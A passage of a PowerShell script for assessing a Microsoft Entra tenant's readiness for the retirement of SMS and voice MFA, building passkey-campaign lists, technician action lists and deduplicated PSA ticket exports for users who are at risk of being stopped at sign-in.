        $step = if ($legacy) { 'Convert to the modern authentication policy, then include in the passkey campaign.' }
        else { 'Include in the passkey registration campaign.' }
        if ($hasPhone) { $step += ' Remove the phone once a surviving method is confirmed.' }
        $step
    }

    return [PSCustomObject]@{
        Rank     = $rank
        Priority = $priority
        Problem  = $problem
        DoThis   = $doThis
        AgeKey   = $ageKey
    }
}

function New-ActionList {
    # The file a technician works top-down and the one that gets attached to a ticket, so
    # it carries exactly what that person needs and nothing else: who, how to reach them,
    # what they hold (in words, not enum spellings), what is wrong, and what to do.
    # Object IDs, raw booleans, and the paragraph-length reasoning stay in the assessment
    # CSV, which remains the evidence record.
    #
    # A function rather than inline export code so the published sample in examples/ can be
    # generated by the same path a real run takes, instead of by something that resembles it.
    param([Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Rows)

    # Band membership, or the lockout flag. Today those pick the same people, because a
    # user with nothing surviving cannot land in Low; the guard makes the headline count
    # and this queue provably the same set rather than coincidentally so.
    $entries = foreach ($row in @($Rows | Where-Object {
                $_.Risk -in @('Critical', 'High', 'Moderate') -or (Test-RowFlag (Get-PropertyValue $_ 'BlockedAtRetirement'))
            })) {
        $verdict = Get-ActionListEntry -Row $row
        [PSCustomObject]@{
            Rank       = $verdict.Rank
            AgeKey     = $verdict.AgeKey
            Priority   = $verdict.Priority
            User       = [string](Get-PropertyValue $row 'DisplayName')
            SignIn     = [string](Get-PropertyValue $row 'UserPrincipalName')
            LastSignIn = Get-FriendlySignInAge ([string](Get-PropertyValue $row 'DaysSinceLastSignIn'))
            Has        = Get-FriendlyMethodName ([string](Get-PropertyValue $row 'AllMethodsRegistered'))
            Problem    = $verdict.Problem
            DoThis     = $verdict.DoThis
        }
    }

    # Queue order: priority, then recently-active first inside a priority (markers sort
    # last), then name. The two sort keys are dropped on the way out.
    return @($entries |
        Sort-Object `
            @{ Expression = 'Rank'; Ascending = $true }, `
            @{ Expression = 'AgeKey'; Ascending = $true }, `
            @{ Expression = 'User'; Ascending = $true } |
        Select-Object Priority, User, SignIn, LastSignIn, Has, Problem, DoThis)
}

function Get-UnlistedNoPasskeyRow {
    # Enabled users counted in UsersWithoutPasskey who are on neither no-passkey list (kept or
    # held back) and not excluded by pattern. By construction there are none. A selector bug
    # once dropped users with nothing registered, and only the narrative's count check noticed,
    # after the lists had gone out. So the run looks for them itself and says which fields
    # decided, instead of leaving a gap to be noticed downstream.
    param(
        [Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Rows,
        [Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Listed
    )

    $listedIds = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    foreach ($entry in $Listed) { [void]$listedIds.Add([string](Get-PropertyValue $entry 'UserId')) }

    foreach ($row in $Rows) {
        if ([string](Get-PropertyValue $row 'PasskeyMethods')) { continue }
        if ([string](Get-PropertyValue $row 'Risk') -eq 'Excluded') { continue }
        if ([string](Get-PropertyValue $row 'AllMethodsRegistered') -eq $script:NoReportRowMarker) { continue }
        # A row with no UserId is held back by the selector as '(not determined)'; it cannot
        # be matched by ID and is already counted among the held-back users.
        $id = [string](Get-PropertyValue $row 'UserId')
        if ([string]::IsNullOrEmpty($id)) { continue }
        if (-not $listedIds.Contains($id)) { $row }
    }
}

function Get-NoPasskeyCandidate {
    # Enabled users who have NOT registered a passkey, with every one of them tagged with
    # why it would be held back from an actionable export. Two files are built from this
    # one function so their counts cannot diverge:
    #
    #   -RequirePhoneMethod off  known, enabled, in-scope users without a registered passkey
    #                            (privileged ones tagged for the caller to hold back). Not
    #                            "everyone without a passkey": unknown registration status and
    #                            pattern-excluded users are outside it. The honest size of the
    #                            passkey rollout.
    #   -RequirePhoneMethod on   the subset who also hold a retiring phone method. The
    #                            registration-campaign targeting list, and a strict subset
    #                            of the file above -- never the whole no-passkey population.
    #
    # What NEITHER file claims, stated here because both filenames invite the readings:
    # it is registration, not usage. A phone method being registered does not mean anybody
    # signed in with SMS recently -- the registration report carries no usage data and
    # nothing in this tool reads sign-in method. And "no passkey" is not "will be locked
    # out": OtherSurvivingMfaMethods exists so a reviewer can tell the two apart, and a
    # user on Microsoft Authenticator is safe on the date and still needs a passkey.
    #
    # Privileged and external users are returned rather than dropped, carrying their
    # PrivilegeSource and ExternalUser tags. The caller splits kept from omitted with
    # Split-NoPasskeyCandidate, which makes kept + omitted = qualifying by construction, and
    # means each omitted count can only ever contain users who would otherwise have been on
    # that file. A user held back for any other reason -- a passkey
    # registered, no phone method, no registration row, excluded by pattern -- never enters
    # this set at all and so cannot inflate it.
    param(
        [Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Rows,

        # The classifications, passed in rather than read from script scope: these
        # file-building helpers are lifted into tests and into examples/New-ExampleOutput.ps1,
        # where an ambient read is a variable nobody can see being consulted.
        [Parameter(Mandatory)][string[]]$PhoneMethods,
        [Parameter(Mandatory)][string[]]$PasskeyMethods,
        [Parameter(Mandatory)][string[]]$SurvivingMfaMethods,

        # On for the SMS/voice campaign file, off for the whole no-passkey population.
        [switch]$RequirePhoneMethod,

        # Who holds a directory role. Membership only -- this function does not decide what
        # privileged means, and never infers it from a name.
        [Parameter(Mandatory)][AllowNull()]$PrivilegedUserIds,
        [Parameter(Mandatory)][AllowNull()]$PrivilegeSources,

        [string]$TenantId = ''
    )

    # No set is not an empty set. Treating $null as "nobody is privileged" would publish every
    # administrator; a caller that genuinely found nobody passes an empty set.
    if ($null -eq $PrivilegedUserIds) {
        throw 'Get-NoPasskeyCandidate needs the privileged-user set. Pass an empty set when discovery found nobody; $null is not a result.'
    }

    $candidates = foreach ($row in $Rows) {
        # Excluded is an explicit operator decision, made with -ExcludeUpnPattern, and it
        # keeps the same meaning here as everywhere else: the row stays in the assessment
        # CSV as a record of what the pattern removed, and is in no count and no campaign.
        if ([string](Get-PropertyValue $row 'Risk') -eq 'Excluded') { continue }

        # Through Get-PropertyValue, not a dot: these helpers are handed rows from an older
        # export in examples/ and in the HTML path, and under StrictMode a direct read of a
        # column that export predates throws rather than skipping the row.
        $allMethodsProperty = $row.PSObject.Properties['AllMethodsRegistered']

        # No registration-report row is an UNKNOWN passkey state, not an absent one.
        # Targeting on data nobody has is worse than a gap, and UsersMissingFromReport
        # already reports that gap. A row without the column at all is unknown too.
        #
        # A BLANK value is not unknown: it is a report row that lists no methods, a user
        # known to hold nothing. Skipping it once dropped exactly the user a campaign most
        # needs -- in a tenant with no MFA requirement, someone who never registered MFA.
        if (-not $allMethodsProperty -or $null -eq $allMethodsProperty.Value) { continue }
        $allMethods = [string]$allMethodsProperty.Value
        if ($allMethods -eq $script:NoReportRowMarker) { continue }

        $methods = @($allMethods -split ';' | ForEach-Object { $_.Trim() } | Where-Object { $_ })

        # -in is case-insensitive, deliberately rather than incidentally: a live tenant has
        # already returned a spelling whose capitalization did not match the enum.
        #
        # Applied from $passkeyMethods, the same list Get-PasskeyMethodList uses, so these
        # files and the PasskeyMethods column cannot disagree. NOT $survivingMfaMethods,
        # which is a different category and would drop every user on Authenticator -- the
        # bulk of a real rollout; and NOT isPasswordlessCapable, which Microsoft defines as
        # covering Windows Hello for Business and Authenticator passwordless phone sign-in
        # alongside FIDO2, so reading it as a passkey answer empties these files for an
        # Entra-joined estate that holds no passkeys at all.
        if (@($methods | Where-Object { $_ -in $PasskeyMethods }).Count -gt 0) { continue }

        $phone = @($methods | Where-Object { $_ -in $PhoneMethods } | Sort-Object -Unique)
        if ($RequirePhoneMethod -and $phone.Count -eq 0) { continue }

        # What they already hold that survives and satisfies MFA alone, phone methods and
        # passkeys taken out. Blank here beside a phone method is the shape that is also
        # BlockedAtRetirement; anything listed means rollout work, not a lockout.
        $otherSurviving = @($methods |
            Where-Object { $_ -in $SurvivingMfaMethods -and $_ -notin $PhoneMethods -and $_ -notin $PasskeyMethods } |
            Sort-Object -Unique)

        $userId = [string](Get-PropertyValue $row 'UserId')
        # Inline rather than through a closure: PSScriptAnalyzer cannot see a parameter
        # used only inside a scriptblock and reports it unused, which has reached CI here
        # twice before.
        $hasRole = (-not [string]::IsNullOrEmpty($userId)) -and $PrivilegedUserIds.Contains($userId)
        # The registration report's own isAdmin flag, as a second opinion. A user it marks as
        # holding an admin role whom role discovery did not find is held back rather than
        # targeted: the disagreement means one of the two reads is wrong, and the safe reading
        # is the one that keeps an administrator out of a bulk campaign. Read as text as well
        # as a bool, because rows from an exported CSV carry 'True'.
        $adminFlag = Get-PropertyValue $row 'IsAdmin'
        $flaggedAdmin = ($adminFlag -eq $true) -or ([string]$adminFlag -eq 'True')
        $privilegeSource = if ([string]::IsNullOrEmpty($userId)) {
            # A row that cannot be matched against the set cannot be shown to be unprivileged.
            '(not determined)'
        }
        elseif ($hasRole) {
            if ($null -ne $PrivilegeSources -and $PrivilegeSources.ContainsKey($userId)) {
                [string]$PrivilegeSources[$userId]
            }
            else { 'Directory role' }
        }
        elseif ($flaggedAdmin) { 'Admin per registration report' }
        else { '' }

        # External users cannot register a passkey in this tenant: "isn't supported for
        # external users in the resource tenant"
        # (https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues).
        # A campaign group is a list of people asked to do exactly that, so they are tagged to
        # be held out. Read as text as well as a bool, like IsAdmin above; a row from an export
        # older than the column reads as not external, which keeps it on the list it was on.
        $externalFlag = Get-PropertyValue $row 'ExternalUser'
        $isExternal = ($externalFlag -eq $true) -or ([string]$externalFlag -eq 'True')

        [PSCustomObject][ordered]@{
            TenantId                 = $TenantId
            Risk                     = [string](Get-PropertyValue $row 'Risk')
            DisplayName              = [string](Get-PropertyValue $row 'DisplayName')
            UserPrincipalName        = [string](Get-PropertyValue $row 'UserPrincipalName')
            UserType                 = [string](Get-PropertyValue $row 'UserType')
            PhoneMethodsRegistered   = ($phone -join '; ')
            OtherSurvivingMfaMethods = ($otherSurviving -join '; ')
            AllMethodsRegistered     = $allMethods
            # Last, like the assessment CSV: a join key, not something anybody reads, and
            # the tie-breaker that makes the sort below total.
            UserId                   = $userId
            # Not published columns. The caller splits on them and then drops them, so the
            # files stay the width a reviewer can read.
            PrivilegeSource          = $privilegeSource
            ExternalUser             = $isExternal
        }
    }

    # Worst band first so a reviewer working top-down meets the most exposed names first,
    # then UPN, then UserId. UserId is the explicit final tie-breaker: unique per user, so
    # two runs over one tenant cannot order the file differently and
    # Compare-EntraSmsVoiceAssessment cannot read a reshuffle as movement.
    $order = @{ Critical = 0; High = 1; Moderate = 2; Low = 3; Informational = 4 }
    return @($candidates | Sort-Object `
        @{ Expression = { if ($order.Contains([string]$_.Risk)) { $order[[string]$_.Risk] } else { 99 } }; Ascending = $true }, `
        @{ Expression = 'UserPrincipalName'; Ascending = $true }, `
        @{ Expression = 'UserId'; Ascending = $true })
}

function Split-NoPasskeyCandidate {
    # One evaluated collection from Get-NoPasskeyCandidate, cut three ways: kept on the file,
    # held back as privileged, held back as external. Every candidate lands in exactly one,
    # so kept + privileged + external = qualifying by construction.
    #
    # Privileged wins over external. A privileged external user is counted as privileged
    # only: privileged accounts are the hand-worked track, PrivilegeSource says why on the
    # row, and counting one person in both buckets would make the omitted counts sum past
    # the users they were taken from.
    param([Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Candidates)

    [PSCustomObject]@{
        Kept              = @($Candidates | Where-Object { -not $_.PrivilegeSource -and -not $_.ExternalUser })
        PrivilegedOmitted = @($Candidates | Where-Object { $_.PrivilegeSource })
        ExternalOmitted   = @($Candidates | Where-Object { -not $_.PrivilegeSource -and $_.ExternalUser })
    }
}

# The published column order for both no-passkey files, named once. Export-AssessmentCsv
# needs it to write a header for a tenant with no candidates, where there is no row to take
# property names from. PrivilegeSource is deliberately absent: it is always blank on a kept
# row, so publishing it would add a column that says nothing.
$script:NoPasskeyCandidateColumns = @(
    'TenantId', 'Risk', 'DisplayName', 'UserPrincipalName', 'UserType',
    'PhoneMethodsRegistered', 'OtherSurvivingMfaMethods', 'AllMethodsRegistered', 'UserId'
)

# The assessment CSV's and the action list's columns, for the same reason: a tenant where
# nobody needs exporting or acting on -- the outcome this tool works toward -- otherwise got
# a file holding only a byte-order mark, which opens as a blank sheet and reads as a failed
# run. tests/Samples.Tests.ps1 holds both lists to the published samples.
$script:AssessmentColumns = @(
    'Risk', 'Reason', 'NextStep', 'BlockedAtRetirement', 'RetirementDate', 'ExternalUser', 'DisplayName', 'UserPrincipalName',
    'UserType', 'IsAdmin', 'InSmsPolicyScope', 'InVoicePolicyScope', 'PerUserMfaState',
    'DaysSinceLastSignIn', 'PhoneMethodsRegistered', 'AllMethodsRegistered', 'SurvivingMfaMethods', 'PasskeyMethods',
    'PrivilegeSource', 'PreferredMethod', 'IsPasswordlessCapable', 'UserId'
)
$script:ActionListColumns = @('Priority', 'User', 'SignIn', 'LastSignIn', 'Has', 'Problem', 'DoThis')

function Get-TicketNextStep {
    # The row already carries NextStep. Recomputing is the fallback for rows handed in
    # from an export that predates the column, so the ticket queue never silently loses
    # its opening instruction.
    param([Parameter(Mandatory)]$Row)

    $existing = Get-PropertyValue $Row 'NextStep'
    if (-not [string]::IsNullOrWhiteSpace($existing)) { return [string]$existing }

    return Get-RemediationStep -Risk ([string]$Row.Risk) `
        -HasPhoneMethodRegistered ([bool]$Row.PhoneMethodsRegistered) `
        -UserType ([string]$Row.UserType) `
        -PhoneMethodsRegistered ([string]$Row.PhoneMethodsRegistered) `
        -ExternalUser:(Test-RowFlag (Get-PropertyValue $Row 'ExternalUser'))
}

function Get-TicketHistory {
    # Users an earlier run already raised a ticket for, as a map of user id to the risk
    # band they were at when it was raised.
    #
    # Without this, a second run regenerates the whole queue and imports a duplicate ticket
    # for everyone who has not remediated yet. On a monthly cadence that is how a PSA queue
    # fills with copies of work already in progress and stops being trusted.
    [CmdletBinding()]
    param([string]$Path)

    $empty = @{}
    if ([string]::IsNullOrWhiteSpace($Path) -or -not (Test-Path -LiteralPath $Path)) { return $empty }

    try {
        $raw = Get-Content -LiteralPath $Path -Raw
        if ([string]::IsNullOrWhiteSpace($raw)) { return $empty }

        $parsed = $raw | ConvertFrom-Json -AsHashtable
        $entries = if ($parsed -is [hashtable] -and $parsed.ContainsKey('Ticketed')) { $parsed['Ticketed'] } else { $parsed }
        if ($entries -isnot [hashtable]) { return $empty }

        $history = @{}
        foreach ($key in $entries.Keys) { $history[[string]$key] = [string]$entries[$key] }
        return $history
    }
    catch {
        # A corrupt history must not stop the assessment. Warn and behave as a first run,
        # which duplicates tickets rather than dropping them; the safe direction.
        Write-Warning "Could not read ticket history at $Path, treating this as a first run. $($_.Exception.Message)"
        return $empty
    }
}

function Save-TicketHistory {
    param(
        [Parameter(Mandatory)][string]$Path,
        [Parameter(Mandatory)][hashtable]$History,

        # Taken as a parameter rather than read out of the caller's scope. These file-writing
        # helpers are lifted into tests and into examples/New-ExampleOutput.ps1, where an
        # ambient read is a variable nobody can see being consulted -- and static analysis
        # flags it as dead in the caller, which is how it reached CI twice.
        [switch]$SkipAclHardening
    )

    $directory = Split-Path -Parent $Path
    if ($directory) { New-ProtectedDirectory -Path $directory -SkipAclHardening:$SkipAclHardening }

    # Object ids and risk bands only. No names, no UPNs: this file sits wherever the
    # operator points it and does not need to carry identifying data to do its job.
    $json = [PSCustomObject]@{
        Schema      = 1
        UpdatedUtc  = (Get-Date).ToUniversalTime().ToString('o')
        Ticketed    = $History
    } | ConvertTo-Json -Depth 4

    Write-ProtectedFile -TargetPath $Path -SkipAclHardening:$SkipAclHardening -Writer {
        param([string]$Destination)
        Set-Content -LiteralPath $Destination -Value $json -Encoding utf8
    }
}

function Test-NeedsTicket {
    # A user needs a ticket if they have never had one, or if they have got worse since
    # the one they had. Somebody who was High last month and is High today is already in
    # somebody's queue; raising it again does not add information.
    param(
        # Empty is allowed and means "ticket them": a row with no object id cannot be
        # matched against history, and dropping it silently is the wrong failure.
        [Parameter(Mandatory)][AllowEmptyString()][string]$UserId,
        [Parameter(Mandatory)][string]$CurrentRisk,
        [Parameter(Mandatory)][AllowEmptyCollection()][hashtable]$History
    )

    if ([string]::IsNullOrWhiteSpace($UserId)) { return $true }
    if (-not $History.ContainsKey($UserId)) { return $true }

    $order = @{ Critical = 0; High = 1; Moderate = 2; Low = 3; Informational = 4; Excluded = 5 }
    $previous = $order[[string]$History[$UserId]]
    $current = $order[$CurrentRisk]

    # An unrecognized band on either side falls back to raising the ticket.
    if ($null -eq $previous -or $null -eq $current) { return $true }

    return ($current -lt $previous)
}

function New-TicketExport {
    # Generic PSA-shaped columns. ConnectWise, Autotask, Halo, and Freshservice all import
    # from a flat CSV; the column names differ per platform, so map them at import time
    # rather than baking one vendor's schema in here.
    param(
        [Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Rows,
        [Parameter(Mandatory)][string]$Path,
        [string]$Customer,
        [int]$MaxIndividual = 50,

        # User ids already ticketed by an earlier run, mapped to the risk band they were at
        # when the ticket was raised. Empty for a first run.
        [AllowEmptyCollection()][hashtable]$History = @{},

        # Forwarded to Export-AssessmentCsv, which writes the ticket file.
        [switch]$SkipAclHardening,

        # The moment the tickets are written for. The caller passes the assessment's start
        # time, so the due dates and wording describe the run rather than whenever this
        # function happens to execute, and the published sample does not change on its own
        # when a deadline passes.
        [datetime]$Now = (Get-Date)
    )

    # The operator's calendar day, as the output file is named.
    $today = if ($Now.Kind -eq [System.DateTimeKind]::Utc) { $Now.ToLocalTime().Date } else { $Now.Date }
    $autoEnable = [datetime]'2026-09-01'
    $retirement = [datetime]'2027-02-01'
    $retirementPassed = $today -ge $retirement

    # Work to the next deadline that has not passed. Before September the pressure is the
    # nudge and the chance to avoid it; after it, the pressure is the hard cutoff. After
    # the cutoff there is no deadline left to work to: a ticket due on a date already gone
    # by lands in the PSA overdue on arrival and looks like a missed SLA, so it is due on
    # the day it is raised instead.
    $primaryDeadline = if ($today -lt $autoEnable) { $autoEnable } elseif (-not $retirementPassed) { $retirement } else { $today }
    $moderateDeadline = if ($retirementPassed) { $today } else { $retirement }
    $company = if ($Customer) { $Customer } else { 'Unassigned' }

    # Everyone in an actionable band, before history is applied. Used to report how many
    # were suppressed, so a near-empty queue reads as "already ticketed" rather than
    # "assessment found nothing".
    $allActionable = @($Rows | Where-Object { $_.Risk -in @('Critical', 'High', 'Moderate') })

    # A user is ticketed once. They come back only if they got worse, because somebody who
    # was High last month and is High today is already in a queue and a second ticket adds
    # no information, just noise the technician has to close.
    $needsTicket = {
        param($row)
        Test-NeedsTicket -UserId ([string]$row.UserId) -CurrentRisk ([string]$row.Risk) -History $History
    }

    $criticalRows = @($Rows | Where-Object Risk -eq 'Critical' | Where-Object { & $needsTicket $_ } | Sort-Object DisplayName)
    # Stranded first, then privileged, then everyone else. When -MaxIndividualTickets cuts
    # this list, this order decides who falls into the bulk ticket -- and it used to be
    # admin-then-alphabetical, so a phone-only "Zoe" actually stopped at sign-in went to
    # the bulk pile while a non-blocked "Aaron" with Authenticator got his own P2. The
    # action list ranks lockout above admin; the tickets now agree with it.
    $highRows = @($Rows | Where-Object Risk -eq 'High' | Where-Object { & $needsTicket $_ } |
        Sort-Object -Property @{ Expression = { Test-RowFlag $_.BlockedAtRetirement }; Descending = $true },
            @{ Expression = 'IsAdmin'; Descending = $true }, DisplayName)
    $moderateRows = @($Rows | Where-Object Risk -eq 'Moderate' | Where-Object { & $needsTicket $_ } | Sort-Object DisplayName)

    $suppressed = $allActionable.Count - ($criticalRows.Count + $highRows.Count + $moderateRows.Count)

    $tickets = [System.Collections.Generic.List[object]]::new()

    function New-Ticket {
        param($Priority, $Summary, $Description, $DueDate, $Category, $ContactName = '', $ContactEmail = '', $UserId = '', $Risk = '')
        return [PSCustomObject][ordered]@{
            Priority     = $Priority
            Summary      = $Summary
            Company      = $company
            ContactName  = $ContactName
            ContactEmail = $ContactEmail
            UserId       = $UserId
            Risk         = $Risk
            Category     = $Category
            DueDate      = $DueDate.ToString('yyyy-MM-dd')
            Status       = 'New'
            Source       = 'Entra SMS/Voice migration assessment'
            Description  = $Description
        }
    }

    # Microsoft Learn: once SMS and voice delivery is retired, a user whose only MFA method
    # is a phone cannot satisfy MFA and meets a mandatory registration prompt
    # (docs/Microsoft-Migration-Background.md). Before the date that is a warning; after
    # it, a description of today.
    #
    # Per row, because the date is: Microsoft gives active Global Administrators and external
    # users until 2027-07-01 (RetirementDate on the row). A row from an export that predates
    # the column takes 2027-02-01, the earlier and so the safer date to work to.
    $rowRetirement = {
        param($row)
        $value = [string](Get-PropertyValue $row 'RetirementDate')
        if ($value -eq '2027-07-01') { [datetime]'2027-07-01' } else { $retirement }
    }
    $rowDeadline = {
        param($row)
        $date = & $rowRetirement $row
        if ($today -lt $autoEnable) { $autoEnable } elseif ($today -lt $date) { $date } else { $today }
    }
    $criticalConsequenceFor = {
        param($row)
        $date = & $rowRetirement $row
        $dateText = $date.ToString('yyyy-MM-dd')
        if ($date -eq $retirement) {
            if ($retirementPassed) {
                "Microsoft-provided`nSMS and voice delivery was retired on 2027-02-01, with no opt-out. If a phone is this`naccount's only MFA method, it is stopped at sign-in now."
            } else {
                "When Microsoft-provided`nSMS and voice delivery is retired on 2027-02-01 this account cannot satisfy MFA and will`nbe blocked at sign-in with no opt-out."
            }
        }
        elseif ($today -ge $date) {
            "Microsoft-provided`nSMS and voice delivery was retired on 2027-02-01, with no opt-out, and the later date`nfor active Global Administrators and external users, $dateText, has passed too. If a phone`nis this account's only MFA method, it is stopped at sign-in now."
        }
        else {
            "Microsoft-provided`nSMS and voice delivery $(if ($retirementPassed) { 'was' } else { 'is' }) retired on 2027-02-01, with no opt-out. As an active Global`nAdministrator or external user this account has until $dateText; from then, if a phone is`nstill its only MFA method, it is stopped at sign-in."
        }
    }
    $stoppedPhrase = if ($retirementPassed) { 'have been stopped at sign-in since 2027-02-01' } else { 'are stopped at sign-in on 2027-02-01' }
    $notStoppedPhrase = if ($retirementPassed) { 'None of these was stopped at sign-in by the 2027-02-01 retirement' } else { 'None of these is stopped at sign-in on 2027-02-01' }

    # The separate external group gets its own ticket shape, in either band: the passkey
    # instruction in the privileged and High tickets is one they cannot follow in this tenant
    # yet (Get-RetirementWording has the sources). One builder, so the two bands cannot drift.
    # A row that predates the ExternalUser column reads as internal.
    $newExternalTicket = {
        param($row)
        $methods = if ($row.PhoneMethodsRegistered) { $row.PhoneMethodsRegistered } else { 'none reported' }
        # A privileged external user keeps P1 and says why: the role is the reason the ticket
        # outranks the rest, and whoever owns the role is the one to ask whether an account
        # from another organization should still hold it. A blank PrivilegeSource with Risk
        # Critical means the registration report's admin flag put the row there.
        $privileged = $row.Risk -eq 'Critical'
        $privilegeLine = ''
        $privilegeAction = ''
        if ($privileged) {
            $source = [string](Get-PropertyValue $row 'PrivilegeSource')
            if (-not $source) { $source = 'admin per registration report' }
            $privilegeLine = "`nPrivileged access: $source"
            $privilegeAction = "`n5. This account holds privileged access in this tenant. Contact the user directly rather than`n   relying on a self-service prompt, and confirm with whoever owns the role that this`n   external account still needs it."
        }
        # A privileged external user who holds a surviving method is not stopped, so the
        # phone-only heading and "replacement method" actions would be wrong. Their Next step
        # comes from the wording, never the row: a row exported before the row carried
        # ExternalPrivilegedNextStep holds the privileged passkey instruction.
        $phoneOnly = Test-RowFlag (Get-PropertyValue $row 'BlockedAtRetirement')
        $heading = if ($phoneOnly) { 'EXTERNAL USER WITH ONLY A PHONE FOR MFA' }
            elseif ($privileged) { 'PRIVILEGED EXTERNAL USER WITH A PHONE METHOD' }
            else { 'EXTERNAL USER IN SMS/VOICE POLICY SCOPE' }
        $nextStep = if ($phoneOnly) { Get-TicketNextStep -Row $row }
            elseif ($privileged) { (Get-RetirementWording -Now $Now).ExternalPrivilegedNextStep }
            else { (Get-RetirementWording -Now $Now).ExternalOtherNextStep }
        $actions = if ($phoneOnly) {
            @"
1. Contact the user, or their organization's administrator, about a replacement method.
2. Have them register Microsoft Authenticator or another surviving method in this tenant,
   or, if their organization uses Microsoft Entra, trust MFA from their home tenant in
   cross-tenant access settings for that organization.
3. Confirm the replacement works with a real sign-in before removing the phone.
"@
        }
        elseif (-not $privileged) {
            # High band: in scope and not phone-only, which can mean a surviving method or,
            # for a user with no phone, nothing registered at all. The steps hold for both.
            @"
1. Leave them out of the passkey registration campaign; its lists already do.
2. Confirm they hold Microsoft Authenticator or another surviving method in this tenant
   (see All registered methods), or, if their organization uses Microsoft Entra, trust MFA
   from their home tenant in cross-tenant access settings for that organization.
3. Remove any phone method only once that is confirmed with a real sign-in.
"@
        }
        else {
            @"
1. Confirm with a real sign-in that the method they already hold in this tenant works
   (see All registered methods), then remove the phone.
2. If their organization uses Microsoft Entra, you can also trust MFA from their home
   tenant in cross-tenant access settings for that organization.
3. Leave the phone registered until that sign-in has succeeded.
"@
        }
        $body = @"
$heading

User: $($row.DisplayName) <$($row.UserPrincipalName)>
Object ID: $($row.UserId)
User type: $($row.UserType)
Registered phone methods: $methods
All registered methods: $($row.AllMethodsRegistered)
Date that applies: $(Get-PropertyValue $row 'RetirementDate')$privilegeLine

Why this ticket exists
$($row.Reason)

Next step
$nextStep

Actions
$($actions.TrimEnd())
4. Do not ask them to register a passkey in this tenant until Microsoft's passkey
   known-issues page no longer lists external users:
   https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues$privilegeAction
"@
        # Their own date, never the 2026-09-01 nudge: the nudge asks for a passkey, which
        # they cannot register here, so it is not a milestone for them.
        $externalDate = & $rowRetirement $row
        $externalDue = if ($today -lt $externalDate) { $externalDate } else { $today }
        $label = if ($privileged) { 'privileged external user' } else { 'external user' }
        New-Ticket -Priority $(if ($privileged) { 'P1 - Critical' } else { 'P2 - High' }) `
            -Summary "MFA method migration ($label): $($row.DisplayName)" `
            -Description $body -DueDate $externalDue -Category 'Identity / MFA migration' `
            -ContactName $row.DisplayName -ContactEmail $row.UserPrincipalName `
            -UserId $row.UserId -Risk $(if ($privileged) { 'Critical' } else { 'High' })
    }

    # Critical: privileged accounts, individually, always. These are never batched.
    # Every external one gets the external ticket, phone-only or not: the privileged
    # ticket's FIDO2 step is one no external user can follow in this tenant.
    foreach ($row in $criticalRows) {
        if (Test-RowFlag (Get-PropertyValue $row 'ExternalUser')) {
            $tickets.Add((& $newExternalTicket $row))
            continue
        }
        $methods = if ($row.PhoneMethodsRegistered) { $row.PhoneMethodsRegistered } else { 'none reported' }
        $body = @"
PRIVILEGED ACCOUNT AT RISK OF BEING STOPPED AT SIGN-IN

User: $($row.DisplayName) <$($row.UserPrincipalName)>
Object ID: $($row.UserId)
Registered phone methods: $methods
All registered methods: $($row.AllMethodsRegistered)
Passwordless capable: No

Why this ticket exists
This account holds a privileged role, is targeted by the Entra SMS/voice authentication
methods policy, and has no phishing-resistant method registered. $(& $criticalConsequenceFor $row)

Next step
$(Get-TicketNextStep -Row $row)

Actions
1. Contact the user and schedule a short session; do not rely on a self-service nudge for
   a privileged account.
2. Register a FIDO2 security key or platform passkey (Windows Hello, iOS, Android).
3. Verify with an actual test sign-in. Registration alone is not confirmation.
4. Confirm the account recovery path does not also depend on a phone number.
5. If this is an emergency-access or break-glass account, confirm the documented exclusion
   strategy still holds and that at least one break-glass account uses a method outside the
   retirement scope.
6. Leave the phone method registered until the passkey is verified working, then remove it.

Do not remove the phone method first. That creates the lockout you are trying to prevent.
"@
        $tickets.Add((New-Ticket -Priority 'P1 - Critical' `
            -Summary "Passkey migration (privileged): $($row.DisplayName)" `
            -Description $body -DueDate (& $rowDeadline $row) -Category 'Identity / MFA migration' `
            -ContactName $row.DisplayName -ContactEmail $row.UserPrincipalName `
            -UserId $row.UserId -Risk 'Critical'))
    }

    # High: individual up to the cap, then batched. The cap exists so a tenant with
    # "All users" targeting does not generate a ticket per employee.
    $individualHigh = @($highRows | Select-Object -First ([math]::Max(0, $MaxIndividual - $criticalRows.Count)))
    $batchedHigh = @($highRows | Select-Object -Skip $individualHigh.Count)

    foreach ($row in $individualHigh) {
        $methods = if ($row.PhoneMethodsRegistered) { $row.PhoneMethodsRegistered } else { 'none reported' }
        if (Test-RowFlag (Get-PropertyValue $row 'ExternalUser')) {
            $tickets.Add((& $newExternalTicket $row))
            continue
        }
        $guestNote = if ($row.UserType -eq 'Guest') { "`n`nGuest account. Passkey support for B2B and internal guest users follows a separate Microsoft timeline. Confirm the user can register before promising a date." } else { '' }
        $body = @"
USER AT RISK OF BEING STOPPED AT SIGN-IN

User: $($row.DisplayName) <$($row.UserPrincipalName)>
Object ID: $($row.UserId)
User type: $($row.UserType)
Registered phone methods: $methods
All registered methods: $($row.AllMethodsRegistered)
Passwordless capable: No

Why this ticket exists
$($row.Reason)

Next step
$(Get-TicketNextStep -Row $row)

Actions
1. Direct the user to register a passkey or Microsoft Authenticator, with guidance for their
   device type.
2. Confirm registration completed. The registration report lags, so verify in the portal or
   re-run the assessment rather than assuming.
3. Leave the existing phone method in place until the new method is confirmed working.$guestNote
"@
        $tickets.Add((New-Ticket -Priority 'P2 - High' `
            -Summary "Passkey migration: $($row.DisplayName)" `
            -Description $body -DueDate (& $rowDeadline $row) -Category 'Identity / MFA migration' `
            -ContactName $row.DisplayName -ContactEmail $row.UserPrincipalName `
            -UserId $row.UserId -Risk 'High'))
    }

    if ($batchedHigh.Count -gt 0) {
        $sample = ($batchedHigh | Select-Object -First 10 | ForEach-Object { "  - $($_.DisplayName) <$($_.UserPrincipalName)>" }) -join "`n"
        # Anyone stranded who overflowed into this ticket is named at the top of it, so a
        # lockout does not disappear into "run a campaign" because the tenant was large.
        # External users are named on their own line: they are not stopped on the date this
        # sentence names, and cannot follow the passkey instruction it leads to.
